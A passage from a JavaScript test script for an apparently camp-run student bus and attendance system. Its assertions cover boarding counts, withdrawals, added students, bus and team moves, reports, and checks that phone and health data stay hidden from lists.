const win3=(id,a,b)=>{const t=Date.now(),s0=mus3(t+a),e0=mus3(t+b),r=row3(id);r[k3('Date')]=s0.slice(0,10);r[k3('From')]=s0.slice(11,16);r[k3('To')]=e0.slice(11,16);};
const wins=(a,b,c,d)=>{win3('S1',...a);win3('S2',...b);win3('S4',...c);win3('S6',...d);['S3','S5'].forEach(i=>win3(i,-90*H3,-89*H3));clr();};
book.Bus=mkSheet([['Student ID','Name','Team name','Bus number','Contact number','Class','Return Bus'],
 ['8101','ط8101','الإحسان','1','99990301','7','1'],['8102','ط8102','الإحسان','1','99990302','8','2'],['8103','ط8103','جبل شمس','2','99990303','10','2'],['8104','ط8104','جبل مدر','4','99990304','11','ولي الأمر'],
 ['8201','ط8201','الكوثر','1','99990305','4','1'],['8202','ط8202','الكوثر','1','99990306','5','1'],['8203','ط8203','الكوثر','1','99990307','6','1']]);
book.Scans.rows.length=1;book.BusLive.rows.length=1;if(book.ExtraStudents)book.ExtraStudents.rows.length=1;
{const uh=book.Users.rows[0];book.Users.rows.slice(1).forEach(x=>{if(/counter/.test(String(x[uh.indexOf('Permissions')])))x[uh.indexOf('Active')]=false;});} // no reception step here
const T3=post({action:'login',username:'Admin',password:'pw-12345'}).token;
const tot=()=>post({action:'leaderSummary',token:T3}).perBus.map(p=>p.bus+':'+p.boarded+'/'+p.total).join(' ');
wins([-H3,H3],[40*H3,44*H3],[70*H3,72*H3],[74*H3,76*H3]);
assert(tot()==='1:0/2 2:0/1 4:0/1','Wednesday: only the 7-11 students count on each bus ('+tot()+')');
let r=post({action:'scan',token:T3,studentId:'8101',op:'board',method:'num',clientId:'bg1'});assert(r.success&&r.total===2,'the scan answer counts his own group (2, not 5)');
{const s=post({action:'leaderSummary',token:T3});assert(s.now.expected===4&&s.now.done===1&&s.now.left===3&&s.later===3&&s.total===7,'leader, Wednesday: the 7-11 journey alone (1 of 4), the three of Friday are «later» '+JSON.stringify([s.now,s.later]));}
post({action:'markArrived',token:T3,bus:'1'});clr();
assert(post({action:'leaderSummary',token:T3}).alerts.some(a=>a.type==='missing'&&a.bus==='1'&&a.missing===1),'Wednesday: bus 1 arrived with one student missing');
const ro=post({action:'roster',token:T3,bus:'1'});assert(ro.students.length===5&&ro.buses.find(b=>b.bus==='1').total===2,'the phone keeps every student of the number (works offline), the bus picker shows the travelling group');
wins([-40*H3,-36*H3],[-H3,H3],[30*H3,32*H3],[34*H3,36*H3]);
book.BusLive.rows.slice(1).forEach(x=>{x[book.BusLive.rows[0].indexOf('UpdatedAt')]=new Date(Date.now()-38*H3);});clr();
assert(tot()==='1:0/3','Friday: the same bus 1 is now the 4-6 one, and buses 2 and 4 are gone ('+tot()+')');
assert(!post({action:'leaderSummary',token:T3}).alerts.some(a=>a.type==='missing'),'Friday: the missing student of Wednesday\'s bus 1 is not reported on Friday\'s bus 1');
assert((post({action:'busLive',token:T3}).buses||[]).length===0,'Friday: Wednesday\'s «arrived» is not shown for the new bus 1');
r=post({action:'scan',token:T3,studentId:'8201',op:'board',method:'num',clientId:'bg2'});assert(r.success&&r.total===3,'Friday: the scan counts the 4-6 group');
{const s=post({action:'leaderSummary',token:T3});assert(s.now.expected===3&&s.now.done===1&&s.now.left===2&&s.later===0,'leader, Friday: the 4-6 journey alone '+JSON.stringify([s.now,s.later]));}
wins([-90*H3,-86*H3],[-60*H3,-56*H3],[-6*H3,-4*H3],[H3,3*H3]);
book.Settings.rows.push(['BusLeg','back']);clr();
assert(/^1:\d\/1 2:\d\/2$/.test(tot()),'the way back: the return buses of 7-11, the student who leaves with his guardian is on no bus ('+tot()+')');
{const row=()=>post({action:'leaderSummary',token:T3}).perBus,b1=()=>row().find(p=>p.bus==='1'),b2=()=>row().find(p=>p.bus==='2');
 const NB=book.Bus.rows;NB.push(['8105','ط8105','جبل شمس','2','99990308','10','2']);clr();
 // 8101 came to the camp on Wednesday (boarded): on the way home he is NOT on the bus until his exit is recorded
 assert(b1().boarded===0&&b1().missing===1,'the way home: a student who only came on Wednesday counts as NOT on the bus');
 let d=post({action:'busStatus',token:T3,bus:'1',status:'departed'});assert(d.success&&d.missing===1&&d.boarded===0,'the way home: the bus leaves with nobody recorded -> 1 missing (it used to say 0)');
 clr();assert(post({action:'leaderSummary',token:T3}).alerts.some(a=>a.type==='missing'&&a.bus==='1'),'the way home: the leader gets the red alert');
 d=post({action:'scan',token:T3,studentId:'8101',op:'board',method:'num',stageId:'S6',clientId:'bg3'});assert(d.success&&d.student.state==='departed'&&d.boarded===1&&d.total===1,'the way home: his exit puts him on the bus');
 {const s=post({action:'leaderSummary',token:T3}).now;assert(s.dir==='out'&&s.done===1&&s.done+s.left+s.withdrawn===s.expected,'leader, the way home: counts who left with this journey '+JSON.stringify(s));}
 clr();assert(b1().boarded===1&&b1().missing===0,'the way home: everybody recorded -> nobody missing (it used to say all missing)');
 post({action:'scan',token:T3,studentId:'8105',op:'withdraw'});
 assert(post({action:'roundSave',token:T3,bus:'1',phase:'depart',absent:['8101'],clientId:'bg4'}).total===1,'the way home: the check round has the students of the bus');
 assert(b2().missing===2,'the way home: the other bus still waits for its students');
 // the reports: who went home is «غادر» (not «لم يصعد»), and the two groups of one bus number are two lines
 clr();let q=post({action:'reportData',token:T3,report:'busAttendance',filters:{status:'departed'}});assert(q.rows.length===1&&q.rows[0].id==='8101'&&q.rows[0].state==='غادر','reports: a student who went home is «غادر»');
 q=post({action:'reportData',token:T3,report:'boardingSummary',filters:{groupBy:'bus'}});const g=k=>q.rows.find(x=>x.key===k);
 assert(g('7-11 · 1').total===1&&g('7-11 · 1').left===1&&g('7-11 · 1').missing===0&&g('4-6 · 1').total===3,'reports: bus 1 of 7-11 and bus 1 of 4-6 are separate lines, the one who left is not missing');
 assert(q.rows.every(x=>x.total===x.boarded+x.left+x.missing+x.withdrawn)&&q.totalRow.total===8&&q.totalRow.left===1,'reports: every line adds up');
 q=post({action:'reportData',token:T3,report:'boardingSummary',filters:{groupBy:'bus',grp:'4-6'}});assert(q.rows.length===1&&q.rows[0].key==='1'&&q.rows[0].total===3,'reports: one group only');
 q=post({action:'reportData',token:T3,report:'studentSheet',filters:{grp:'7-11'}});assert(q.rows.length===5&&q.rows.every(x=>Number(x.cls)>=7),'reports: the unified sheet for one group');
 q=post({action:'reportData',token:T3,report:'campSummary'}).sections[0].kpis;assert(q.reduce((n,x,i)=>i?n+x.value:n,0)===q[0].value,'reports: the camp summary adds up with «غادروا»');}
{ // a last-minute withdrawal: out of every count and list, still in the sheet, and back with one press
 wins([-H3,H3],[40*H3,44*H3],[70*H3,72*H3],[74*H3,76*H3]);const set0=book.Settings.rows.pop();clr();
 const NB=book.Bus.rows,h=NB[0],cS=h.length;const st=(id,op,x)=>post(Object.assign({action:'studentStatus',token:T3,studentId:id,op},x||{}));
 assert(st('8102','out').code==='NO_COLUMN','withdrew: no Status column -> said clearly, nothing changed');
 h.push('Status');NB.slice(1).forEach(x=>{while(x.length<cS+1)x.push('');});clr();
 const row=id=>NB.find(x=>x[0]===id),bus1=()=>post({action:'leaderSummary',token:T3}).perBus.find(p=>p.bus==='1'),tot0=post({action:'leaderSummary',token:T3}).total,b0=bus1().total;
 post({action:'createUser',token:T3,username:'wdSup',password:'wd-12345',fullName:'مشرف',role:'supervisor',permissions:['checkin'],assignedBus:'1'});const ts=post({action:'login',username:'wdSup',password:'wd-12345'}).token;
 assert(!post({action:'studentStatus',token:ts,studentId:'8102',op:'out'}).success&&row('8102')[cS]==='','withdrew: a bus supervisor cannot');
 assert(st('8101','out').code==='ARRIVED'&&row('8101')[cS]==='','withdrew: refused for a student already recorded on the bus or in the camp');
 assert(st('8102','out',{reason:'ظرف عائلي'}).success&&/^انسحب · .+ · ظرف عائلي$/.test(row('8102')[cS])&&row('8102')[1]==='ط8102','withdrew: written in the Status cell with time and reason, the name stays');
 assert(st('8102','out').repeated,'withdrew: a second press changes nothing');
 assert(bus1().total===b0-1&&post({action:'leaderSummary',token:T3}).total===tot0-1,'withdrew: out of the bus count and of the total at once');
 assert(!post({action:'roster',token:T3,bus:'1'}).students.some(s=>s.id==='8102'),'withdrew: not on the arrival list');
 for(const id of ['busAttendance','studentSheet'])assert(!post({action:'reportData',token:T3,report:id,filters:{}}).rows.some(x=>x.id==='8102'),'withdrew: not in the report '+id);
 assert(!post({action:'printList',token:T3}).students.some(s=>s.id==='8102')&&!post({action:'shirtList',token:T3}).students?.some(s=>s.id==='8102'),'withdrew: not on the printed lists');
 let q=post({action:'scan',token:ts,studentId:'8102',op:'board',method:'num'});assert(!q.success&&q.withdrew&&/انسحب/.test(q.error),'withdrew: if he is scanned at the bus the supervisor is told why');
 q=post({action:'lookup',token:ts,q:'8102'});assert(q.results.length===0&&q.withdrew===true&&post({action:'lookup',token:ts,q:'9999'}).withdrew===false,'withdrew: the search says it too');
 q=post({action:'busMoveFind',token:T3,q:''});assert(q.gone.length===1&&q.gone[0].id==='8102'&&/ظرف/.test(q.gone[0].withdrew)&&q.total===tot0-1&&!JSON.stringify(q).includes('9999'),'withdrew: the administrator sees the list, without phones');
 {const ld=()=>post({action:'leaderAll',token:T3}).extra;delete cache.leader_x1;q=ld();assert(q.gone.length===1&&q.gone[0].id==='8102'&&/ظرف/.test(q.gone[0].note)&&q.coming===tot0-1&&!JSON.stringify(q.gone).includes('9999')&&!('phone' in q.gone[0])&&!('contact' in q.gone[0]),'withdrew: the leader sees the same list, without phones');
  // the live sum: registered + added - withdrew = coming, for every way of adding
  const sum=(x,m)=>assert(x.registered+x.added.length-x.gone.length===x.coming,'live sum adds up: '+m+' ('+[x.registered,x.added.length,x.gone.length,x.coming]+')');
  { // the heavy half is prepared ahead and never hides a change made in the app
   ctx.keepWarm_();assert(!!cache.leader_x1,'keepWarm prepares the leader screen');const t0=ld().coming;
   st('8104','out');assert(ld().coming===t0-1,'a withdrawal shows at once, not after the cache');st('8104','back');assert(ld().coming===t0,'and back');}
  const fresh=()=>{clr();delete cache.leader_x1;return ld();};const a0=fresh();sum(a0,'start');
  const ad=post({action:'studentAdd',token:T3,name:'مضاف جديد تماما',cls:'8',bus:'1',clientId:'sum1'});assert(ad.success,'added from the platform');
  {const n0=NB.length;assert(post({action:'studentAdd',token:T3,name:'مضاف جديد تماما',cls:'8',bus:'1',clientId:'sum1'}).repeated&&NB.length===n0,'a repeated request writes nothing twice');}
  let a=fresh();sum(a,'added from the platform');assert(a.added.length===a0.added.length+1&&a.coming===a0.coming+1&&a.registered===a0.registered&&a.added.some(s=>s.id===ad.id&&s.at&&s.by),'the added student is listed with the time and by whom');
  const keep=NB.length,nr=(id,nm,stt)=>{const x=NB[1].map(()=>'');x[0]=id;x[1]=nm;x[cS]=stt;NB.push(x);};
  nr('8801','يدوي في الشيت','إضافة');nr('8802','يدوي بلا علامة','');nr('','بلا رقم','');
  a=fresh();sum(a,'rows typed in the sheet');assert(a.coming===a0.coming+3&&a.added.some(s=>s.id==='8801')&&a.registered===a0.registered+1&&a.noId===(a0.noId||0)+1,'typed in the sheet: «إضافة» is listed as added, without it he counts as registered, without a number he is reported');
  st(ad.id,'out');a=fresh();sum(a,'an added student withdrew');assert(a.gone.length===a0.gone.length+1&&a.coming===a0.coming+2,'an added student who withdrew leaves the total');
  { // the student is written in the Bus tab itself; corrected from the screen; the report
   const R=()=>NB.find(x=>x[0]===ad.id),col=n=>h.indexOf(n);
   assert(/^انسحب · .* \[إضافة · .+\]$/.test(R()[cS]),'added then withdrew: the Status keeps both ('+R()[cS]+')');
   let g=post({action:'reportData',token:T3,report:'rosterChanges'}),k=g.sections[0].kpis.map(x=>x.value);assert(g.success&&k[0]+k[1]-k[2]===k[3]&&k[3]===a.coming&&k[1]===a.added.length&&k[2]===a.gone.length,'report added/withdrawn: same numbers as the leader screen ('+k+')');
   assert([1,2].map(i=>g.sections[i].kpis[3].value).reduce((x,y)=>x+y)===k[3]&&g.sections[3].table.totalRow.go===k[3]&&g.sections[3].table.totalRow.back===k[3],'report: groups and buses add up to the final number');
   assert(g.sections[4].table.rows.length===k[1]&&g.sections[5].table.rows.length===k[2]&&g.sections[5].table.rows.some(x=>x.id==='8102'&&x.why==='ظرف عائلي')&&!/9999|إضافة ·/.test(JSON.stringify(g)),'report: both lists, with the reason, no phones');
   st(ad.id,'back');assert(/^إضافة · /.test(R()[cS])&&R()[1]==='مضاف جديد تماما','came back: he is «added» again');
   const ed=(id,x)=>post(Object.assign({action:'studentEdit',token:T3,studentId:id,name:'مضاف جديد تماما',cls:'8',bus:'1'},x||{}));
   let e=ed(ad.id,{name:'مضاف مصحح الاسم',shirt:'l',contact:'٩٩١٢٣٤٥٦',medical:'ربو',tid:'s7777'});assert(e.success&&R()[1]==='مضاف مصحح الاسم'&&(col('Contact number')===-1||R()[col('Contact number')]==='96899123456'),'edit: written in his row');
   const li=post({action:'studentAddList',token:T3}),me=li.added.find(x=>x.id===ad.id);assert(li.inSheet&&me.canEdit&&me.name==='مضاف مصحح الاسم'&&!/99123456|ربو/.test(JSON.stringify(li)),'the list never sends back the phone or the health notes');
   assert(ed('8101',{name:'محاولة تعديل'}).code==='NOT_ADDED','edit: a registered student is not changed from here');
   assert(ed(ad.id,{name:'ط8101'}).code==='DUPLICATE_NAME'&&ed(ad.id,{bus:'99'}).code==='BAD_REQUEST'&&ed(ad.id,{contact:'12'}).code==='BAD_PHONE'&&ed('zz').code==='NOT_FOUND','edit: the same checks as adding');
   assert(!post({action:'studentEdit',token:ts,studentId:ad.id,name:'مشرف يعدل',cls:'8',bus:'1'}).success,'edit: a bus supervisor cannot');
   const n0=NB.length;
   assert(post({action:'studentAdd',token:T3,name:'صاحب رقم مكرر',cls:'8',bus:'1',id:'8101'}).code==='DUPLICATE_ID'&&post({action:'studentAdd',token:T3,name:'صاحب رقم غريب',cls:'8',bus:'1',id:'ab ('}).code==='BAD_ID'&&NB.length===n0,'own number: a used or odd one is refused');
   const o=post({action:'studentAdd',token:T3,name:'صاحب رقم رسمي',cls:'5',bus:'guardian',id:'٨٨٥٥',clientId:'own1'});assert(o.success&&o.id==='8855'&&NB[NB.length-1][0]==='8855'&&NB[NB.length-1][col(h.includes('Bus number')?'Bus number':h.find(x=>/bus/i.test(x)))]==='ولي الأمر','own number and «with his guardian» are written as in the sheet');
   post({action:'scan',token:ts,studentId:ad.id,op:'board',method:'num'});assert(ed(ad.id,{name:'مضاف مصحح الاسم',cls:'9'}).code==='ARRIVED','edit: class/bus locked once he is recorded');
   const SR=book.Scans.rows;for(let i=SR.length-1;i>0;i--)if(SR[i].includes(ad.id))SR.splice(i,1);}
  NB.length=keep-1;clr();delete cache.leader_x1;} // keep-1: the student added from the platform is in this tab too
 assert(post({action:'checkStudentSheet',token:T3}).report.notes.some(n=>/انسحبوا.*: 1$/.test(n)),'withdrew: the sheet check tells how many');
 q=post({action:'studentAdd',token:T3,name:'ط8102',cls:'8',bus:'1'});assert(q.code==='WITHDREW','withdrew: he is not added a second time ('+q.code+')');
 assert(st('8102','back').success&&row('8102')[cS]===''&&bus1().total===b0&&post({action:'scan',token:ts,studentId:'8102',op:'board',method:'num'}).success,'came after all: back in the counts and can board');
 row('8103')[cS]='انسحب';clr();assert(!post({action:'roster',token:T3,bus:'2'}).students.some(s=>s.id==='8103'),'withdrew: typed by hand in the sheet works the same');row('8103')[cS]='';
 book.ExtraStudents.rows.push(['X1','ط يدوي','7','الإحسان','1','M','',new Date(),'Admin',true,'','','','','','']);clr();
 assert(st('X1','out').success&&!post({action:'roster',token:T3,bus:'1'}).students.some(s=>s.id==='X1')&&st('X1','back').success&&post({action:'roster',token:T3,bus:'1'}).students.some(s=>s.id==='X1'),'withdrew: a student added by hand, both ways');
 book.ExtraStudents.rows.pop();
 // the 33 teams of the camp fit in the results screen
 const T33=Array.from({length:33},(_,i)=>'فريق'+(i+1));q=post({action:'teamsSave',token:T3,teams:T33});assert(q.success&&q.teams.length===33&&post({action:'mediaList',token:T3}).teams.length===33,'33 teams are kept and shown');
 q=post({action:'resSaveBatch',token:T3,competition:'كل الفرق',rows:T33.map((t,i)=>({team:t,points:i}))});assert(q.success&&q.saved===33,'33 results are saved at once');
 book.Results.rows=book.Results.rows.filter(x=>x[2]!=='كل الفرق');
 NB.forEach(x=>x.length=cS);book.Scans.rows=book.Scans.rows.filter(x=>x[1]!=='8102');book.Settings.rows.push(set0);clr();}
book.Settings.rows.pop();delete book.Stages;clr();
assert(/^1:\d\/5 2:\d\/2 4:\d\/1$/.test(tot()),'no Stages tab: counted by the number alone, as before ('+tot()+')');
}
// ---- the cap colour is found by the team NAME of the final sheet (and still by the old «7-9 · 01» label)
{const src=fs.readFileSync(__dirname+'/../ui.js','utf8'),a=src.indexOf('var CAPS_'),b=src.indexOf('function capOf('),e=src.indexOf('\n}',b)+2;
 const cx={window:{}};vm.createContext(cx);vm.runInContext(src.slice(a,e),cx);const cap=t=>{const c=cx.capOf(t);return c&&c.name;};
 const AN=run('ACT_NAMES_'),AC=run('actCaps_()');let ok=0,n=0;Object.keys(AN).forEach(cat=>AN[cat].forEach((t,i)=>{n++;if(cap(t)&&cap(t)===cap(cat+' · '+(i+1)))ok++;}));
 assert(n===33&&ok===33,'every team name (4-6, 7-9, 10-11) of the activities gets the cap of its number ('+ok+'/33)');
 assert(cap('المؤمّل')===cap('4-6 · 14')&&cap('خاتم الأنبياء')===cap('4-6 · 1')&&cap('الحِلم')===cap('7-9 · 9')&&cap('فريق آخر')===null&&cap('')===null,'4-6 names, a name with or without tashkeel, an unknown name has no colour');}
{const A=post({action:'login',username:'Admin',password:'pw-12345'}).token,r=post({action:'directory',token:A});assert(r.success&&r.students.length&&r.students.every(x=>Object.keys(x).join()==='id,name,team,cls,bus,back,guardian,tid'),'directory: names, team, class and bus only (no phone, no health)');
assert(!post({action:'directory',token:'x'}).success,'directory: signed in only');}
// move «from -> to»: buses and teams, several at once, administrator only, all or nothing
{const A=post({action:'login',username:'Admin',password:'pw-12345'}).token,L=()=>post({action:'moveList',token:A});let m=L();assert(m.success&&m.students.length&&m.buses.length>1&&m.teams.length,'move: the lists');
const sh=m.students.filter(s=>!s.manual&&s.go&&s.go!=='ولي الأمر'&&s.band),a=sh[0],to=m.buses.find(b=>b!==a.go),M=(o)=>post(Object.assign({action:'moveStudents',token:A,kind:'bus',leg:'go',from:a.go,to,ids:[a.id]},o));
assert(!M({token:post({action:'login',username:'tent1',password:'te-12345'}).token}).success,'move: administrator only');
assert(M({ids:[a.id,'no-such']}).code==='NOT_FOUND'&&L().students.find(s=>s.id===a.id).go===a.go,'move: one bad student, nobody moves');
let r=M({clientId:'mv1',reason:'طلب إداري'});m=L();assert(r.success&&r.moved===1&&m.students.find(s=>s.id===a.id).go===to&&m.log[0].note.indexOf('طلب إداري')!==-1,'move: bus changed and logged');
{const d=post({action:'directory',token:A}).students;assert(d.find(s=>s.id===a.id).moves[0].note.indexOf('طلب إداري')!==-1&&d.filter(s=>s.moves).length===1,'directory: only the moved student carries his move');}
assert(M({clientId:'mv1'}).repeated&&M({}).code==='CHANGED','move: a retry is recorded once, a stale list is refused');
assert(M({from:to,to:a.go}).success,'move: back again');
{const h=book.Bus.rows[0],id=m.students.find(s=>s.id!==a.id&&s.team===a.team&&!s.manual).id;book.Bus.rows.find(r=>String(r[h.indexOf('Student ID')])===id)[h.indexOf('Team name')]='فريق ثان';for(const k of Object.keys(cache))if(/^students/.test(k))delete cache[k];}
m=L();const other=m.students.find(s=>s.band===a.band&&s.team&&s.team!==a.team);
if(other){const T=(o)=>post(Object.assign({action:'moveStudents',token:A,kind:'team',from:a.team,to:other.team,ids:[a.id]},o));assert(T({}).success&&L().students.find(s=>s.id===a.id).team===other.team&&/الفريق/.test(L().log[0].note),'move: team changed and logged');assert(T({from:other.team,to:a.team}).success,'move: team back');}else assert(false,'move: no second team in the test data');
const far=m.students.find(s=>s.band&&s.band!==a.band&&s.team);if(far)assert(M({kind:'team',from:a.team,to:far.team}).code==='WRONG_BAND','move: not into a team of other grades');else assert(false,'move: no other grades in the test data');}
{ const A=post({action:'login',username:'Admin',password:'pw-12345'}).token, BH=book.Bus.rows[0], row=book.Bus.rows[2], k=BH.indexOf('Bus number'), was=row[k], id=String(row[BH.indexOf('Student ID')]);
  const fresh=()=>post({action:'leaderAll',token:A}).extra.guardians;
  row[k]='ولي الأمر'; for (const key in cache) delete cache[key];
  const g=fresh().find(x=>x.id===id); assert(g && g.name && !('phone' in g) && typeof g.young==='boolean' && 'at' in g,'leader: a guardian student is listed by name, without a phone');
  row[k]=was; for (const key in cache) delete cache[key];
  assert(!fresh().some(x=>x.id===id && !x.at),'leader: a bus student is not listed as expected with a guardian'); }
// the registration tab follows every change made from the platform (team, bus, return, withdrawal, new student), and nothing else in it moves
{ const A=post({action:'login',username:'Admin',password:'pw-12345'}).token, clr=()=>{for(const k in cache)if(/^students|leader/.test(k))delete cache[k];}, B=book.Bus.rows, BH=B[0], keep=JSON.stringify(B);
  ['Status','Return Bus'].forEach(n=>{if(!BH.includes(n)){BH.push(n);}});clr();
  const L=()=>post({action:'moveList',token:A}), m=L(), a=m.students.find(s=>!s.manual&&s.band&&s.team&&s.go&&s.go!=='ولي الأمر'), oth=m.students.find(s=>s.team&&s.team!==a.team&&s.band===a.band&&!s.manual), to=m.buses.find(b=>b!==a.go);
  const H=['الرقم','اسم الطالب','المخيم','الصف','لون الفريق','اسم الفريق','رقم المنطقة (Zone)','رقم الباص','هاتف الطالب'];
  book['students-2026-12-25']=mkSheet([H].concat(m.students.filter(s=>!s.manual).map(s=>[s.id,s.name,'م',s.cls,'لون '+s.team,s.team,'z'+s.team,s.go,'سر'])));
  const R=()=>book['students-2026-12-25'].rows, row=id=>R().find(r=>String(r[0])===id), at=n=>R()[0].indexOf(n), before=JSON.stringify(R().filter(r=>String(r[0])!==a.id).map(r=>r.slice(0,9)));
  const M=o=>post(Object.assign({action:'moveStudents',token:A,ids:[a.id]},o));
  assert(M({kind:'bus',leg:'go',from:a.go,to}).success&&row(a.id)[at('رقم الباص')]===to,'registration tab: the bus follows');
  assert(at('باص الرجوع')===9&&at('الحالة')===10&&R().slice(1).every(r=>r[9]!==undefined),'registration tab: return bus and status are added once, for everybody');
  if(oth){assert(M({kind:'team',from:a.team,to:oth.team}).success&&row(a.id)[5]===oth.team&&row(a.id)[4]==='لون '+oth.team&&row(a.id)[6]==='z'+oth.team,'registration tab: the team, its colour and its zone follow');}else assert(false,'no second team in the test data');
  const back=L().students.find(s=>s.id===a.id).back, tb=m.buses.find(b=>b!==back);assert(M({kind:'bus',leg:'back',from:back,to:tb}).success&&row(a.id)[9]===tb&&R()[0].length===11,'registration tab: the return bus follows, no column is added twice');
  const fr=m.students.find(s=>!s.manual&&s.id!==a.id&&!post({action:'busMoveFind',token:A,q:s.id}).results[0].state);
  assert(post({action:'studentStatus',token:A,studentId:fr.id,op:'out'}).success&&row(fr.id)[10]==='انسحب'&&post({action:'studentStatus',token:A,studentId:fr.id,op:'back'}).success&&row(fr.id)[10]==='','registration tab: withdrawn and back');
  const n=R().length,q=post({action:'studentAdd',token:A,name:'مستجد لتبويب التسجيل',cls:a.cls,team:oth.team,bus:a.go,contact:'99123456',shirt:'M'});assert(q.success&&R().length===n+1&&row(q.id)[1]==='مستجد لتبويب التسجيل'&&row(q.id)[4]==='لون '+oth.team&&row(q.id)[7]===a.go,'registration tab: a new student gets his row ('+JSON.stringify(q).slice(0,90)+')');
  assert(JSON.stringify(R().filter(r=>String(r[0])!==a.id&&String(r[0])!==q.id).map(r=>r.slice(0,9)))===before,'registration tab: nobody else changed');
  // a full bus takes nobody, from any screen
  const g=a.band==='4-6'?'5':'8',cnt=()=>L().students.filter(s=>s.go===to&&(s.band==='4-6')===(g==='5')).length;for(let i=0;cnt()<49&&i<60;i++){const r=BH.map(()=>'');r[BH.indexOf('Student ID')]='F'+i;r[BH.indexOf('Name')]='مالئ '+i;r[BH.indexOf('Class')]=g;r[BH.indexOf('Bus number')]=to;B.push(r);clr();}
  const z=B.length;assert(cnt()===49&&post({action:'studentAdd',token:A,name:'لا مقعد له هنا',cls:g,bus:to}).code==='BUS_FULL'&&B.length===z,'a full bus: a new student is refused');
  const ot=L().students.find(s=>!s.manual&&s.go!==to&&s.go!=='ولي الأمر'&&(s.band==='4-6')===(g==='5'));assert(ot&&post({action:'busMove',token:A,studentId:ot.id,leg:'go',to}).code==='BUS_FULL','a full bus: the single move is refused');
  // a problem in the registration tab never stops the change itself
  const w=book['students-2026-12-25'];w.getDataRange=()=>{throw new Error('x');};assert(post({action:'busMove',token:A,studentId:a.id,leg:'back',to:back}).success,'registration tab broken: the move is still saved');
  delete book['students-2026-12-25'];const old=JSON.parse(keep);B.length=0;old.forEach(r=>B.push(r));clr(); }
// a student who comes with the other group: the arrival day moves him, his class and the way home do not change
{const A=post({action:'login',username:'Admin',password:'pw-12345'}).token,clr=()=>{for(const k of Object.keys(ctx.__cache||{}))delete ctx.__cache[k];run('clearStudentsCache_')();};
  run('SETUP_createStages')();clr();
  clr();const kid=run('readStudents_')(true).students.find(s=>!s.manual&&!s.day&&run('gradeOf_')(s.cls)>=7);
  assert(!!kid,'arrival day: a grade 7-11 student to test with');
  if(kid){const inc=()=>{clr();const st=run('readStudents_')(true).students.find(x=>x.id===kid.id);return run('readStages_')().filter(x=>run('stageIncludes_')(x,st)).map(x=>x.id).join(',');};
    const before=inc(),r=post({action:'arrivalDay',token:A,studentId:kid.id,day:'fri',clientId:'day1'}),after=inc();
    assert(r.success&&before.split(',').includes('S1')&&after.split(',').includes('S2')&&!after.split(',').includes('S1'),'arrival day: moved to Friday he is in the Friday arrival, not Wednesday');
    assert(after.split(',').includes('S6')&&!after.split(',').includes('S4'),'arrival day: the way home stays by his class');
    assert(post({action:'arrivalDay',token:A,studentId:kid.id,day:'fri',clientId:'day2'}).code==='SAME'&&post({action:'arrivalDay',token:A,studentId:kid.id,day:'x',clientId:'day3'}).code==='BAD_REQUEST','arrival day: same day / unknown day are refused');
    assert(!post({action:'arrivalDay',token:post({action:'login',username:'sup2',password:'p2-12345'}).token,studentId:kid.id,day:'',clientId:'day4'}).success,'arrival day: administrator only');
    assert(post({action:'arrivalDay',token:A,studentId:kid.id,day:'',clientId:'day5'}).success&&inc()===before,'arrival day: back to «by class» restores him');}}
console.log(fails?`\n${fails} FAILED`:'\nALL PASSED');
